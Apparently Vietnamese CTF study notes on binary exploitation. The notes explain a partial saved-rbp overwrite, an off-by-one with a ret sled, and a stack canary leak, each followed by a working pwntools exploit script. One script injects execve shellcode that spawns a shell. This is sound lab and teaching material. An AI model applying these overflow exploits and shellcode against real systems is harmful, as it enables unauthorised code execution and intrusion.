![image](https://hackmd.io/_uploads/rJOi1tEEzg.png)
Do có lỗi bof phía trên nên ta có thể ghi đè 2 byte của `saved_rbp`, ta sẽ lợi dụng điều này để khiển stack tới vị trí ta mong muốn.
Ta sẽ tìm địa chỉ username bằng cách đặt breakpoint tại hàm read
![image](https://hackmd.io/_uploads/HkSRjaNEGe.png)
Vị trí `rsi` trỏ tới chính là vị trí của username, ở đây ta chỉ có thể ghi đè được 2 byte cuối của `saved_rbp` `0x00007fffffffd9f0` là `d9f0`.
![image](https://hackmd.io/_uploads/S1GCaaVEzl.png)
Khi nhảy lại hàm main ta thấy `rbp - 0x20`( kích thước tối đa của biến. vậy nếu ta phải cộng thêm 20 để nó trỏ tới đúng `saved_rbp`.
## Script
```python=
from pwn import *

context.binary = exe = ELF('./bof9', checksec = False)

p =process(exe.path)

p.recvuntil(b'user: ')
stack_leak = int(p.recvline(), 16)
log.info("Stack leak " + hex(stack_leak))

input()

username_addr = stack_leak - 0x30
fake_saved_rbp = username_addr + 0x20
payload = p64(0x13371337)
payload += p64(0xdeadbeef)
payload += p64(0xcafebabe)
payload += p64(0)
# payload += p64(fake_saved_rbp)[:2] # lấy từ đầu cho đến 2 byte 
payload += p16(fake_saved_rbp & 0xffff)
p.sendafter(b'Username: ', payload)
p.sendafter(b'Password: ', b'A' *8)

p.interactive()

```
## bof10 : Off By One
Load vào IDA
![image](https://hackmd.io/_uploads/SydsKzcEGx.png)
![image](https://hackmd.io/_uploads/HyTEiM5VGx.png)
Ở đây ta thấy hàm main có s cho nhập 80 bytes , fgets nhập 80 bytes, `play_game`có s nhập 512 bytes, scanf nhập 512 bytes, vậy lỗi ở đâu ?
Với trường hợp ngữ cảnh bài này,fgets thì cho nhập bytes từ 0 - 79 , bytes 80 sẽ là NULL, còn scanf cho nhập 512 bytes, thêm bytes thứ 513 sẽ là NULL, ra ngoài buffer
![image](https://hackmd.io/_uploads/HkGO6zqEMx.png)
NX tắt => stack thực thi được
PIE tĩnh => Sử dụng đc lại gadget
ASlR bật => địa chỉ stack random
![image](https://hackmd.io/_uploads/BybKtrcVGg.png)
Ta thấy khi nhập đủ 512 thì byte cuối bị ghi đè `00` ( gọi là lsb) ( Phần này thuộc `saved_rbp`).
Do sự ngẫu nhiên của ASLR và khoảng dịch chuyển biến động của RBP sau khi bị sửa byte cuối, con trỏ lệnh sẽ nhảy vào các vị trí không cố định trong bộ đệm.
Để giải quyết vấn đề này, ta sẽ tạo ra một cấu trúc Payload bao gồm: [Chuỗi lệnh RET] + [Địa chỉ con trỏ Shellcode] + [Shellcode].
Cơ chế hoạt động: Hàng loạt địa chỉ của lệnh ret được chèn nối tiếp nhau (Ret Sled). Dù RIP rơi vào bất kỳ vị trí nào trong dải này, CPU sẽ tuần tự thực thi lệnh ret (bằng cách thực hiện pop liên tục trên stack) cho đến khi nạp đúng con trỏ chứa địa chỉ shellcode vào RIP
![image](https://hackmd.io/_uploads/HJqgoY5NMe.png)
Ta có thể dùng 1 chuỗi để đánh dấu chuỗi shellcode
![image](https://hackmd.io/_uploads/H1HwnK94Me.png)
Từ đó ta tìm được offset giữa `stack_leak` và shellcode là 0x88
```python=
from pwn import *

exe = ELF("./bof10")

while True:
    try:
        p = process("./bof10")

        p.sendlineafter(b'Your name: ',b'giangnd')
        p.recvuntil(b'a gift for you: ')
        stack_leak = int(p.recvuntil(b'\n',drop=True),16)
        print("Stack leak: ",hex(stack_leak))

        shellcode = asm(
            '''
            mov rax, 0x3B
            mov rdi, 29400045130965551
            push rdi
            mov rdi, rsp
            xor rsi, rsi
            xor rdx, rdx

            syscall 
            ''',arch = 'amd64'
        )

        ret_addr = 0x0000000000401357
        payload = p64(ret_addr) * 0x30
        payload += p64(stack_leak - 0x88)
        payload += shellcode
        payload = payload.ljust(0x200, b'A')

        p.sendlineafter(b'Say something: ',payload)
        p.recvuntil(b'\n',drop=True)
        p.sendline(b'echo hihi')
        resp = p.recvline(timeout=1)

        if b'hihi' in resp:
            print("[+] How can someone be both handsome and lucky?")
            p.interactive()
    except:
        print("[+] I think you need luck. Try again.")

```
Đại khái theo mình hiểu là khi ghi đè 2 byte cuối của `saved_rbp` thành `00` thì khi hàm main kết thúc (lệnh leave; ret), thì nó sẽ nhảy vào cái cái rbp này , thì tùy vào may rủi thì nó sẽ trỏ đến shellcode được chèn vào trong stack.

# Canary
![image](https://hackmd.io/_uploads/rJilk5oEfg.png)
Thông thường, ở đầu 1 hàm, một giá trị ngẫu nhiên, gọi là canary, được tạo và được chèn vào cuối vùng rủi ro cao nơi stack có thể bị tràn. Ở cuối hàm, nó sẽ được kiểm tra xem giá trị canary này có bị sửa đổi không. Nếu có sẽ ngay lập tức exit chương trình.
Vậy thì ta hiểu rằng nếu overwrite biến cục bộ với nhau trong buffer thì không vấn đề gì. Nhưng nếu overwrite làm thay đổi giá trị canary, thì khi kiểm tra ở cuối hàm, chương trình sẽ phát hiện và kết thúc ngay lập tức.
![image](https://hackmd.io/_uploads/rkzOE5oVGl.png)
## luyện tập
![image](https://hackmd.io/_uploads/r1BYw9jNGg.png)
Ta có hàm read không có tự động thêm byte NULL vào cuối nên ta có thể leak được canary 
![image](https://hackmd.io/_uploads/rJZb3qs4fe.png)
Ta có offset từ payload tới canary là `0x128` đồng thời + thêm 1 byte nữa để ghi đè byte `00` cuối canary vì có hàm read đọc đến `00` nó sẽ ngắt nên phải ghi đè để nó tiếp tục in ra cho mình.
Chương trình còn có hàm win thì ta sẽ ghi đè địa chỉ , `ret2win`
```python=
from pwn import *

context.binary = exe = ELF('./canary', checksec = False)

p = process(exe.path)
payload = b'A' * (296+1)
p.sendafter(b'name: ', payload)
p.recvuntil(b'A'*297)
canary = u64(b'\0' +p.recv(7))
print("Canary: ", hex(canary))

payload = b'A' * (296-0x20)
payload += p64(canary)
payload += p64(0)                # saved_rbp
payload += p64(exe.symbols['win'] + 8)
p.sendafter(b'feedback: ', payload   )



p.interactive()
```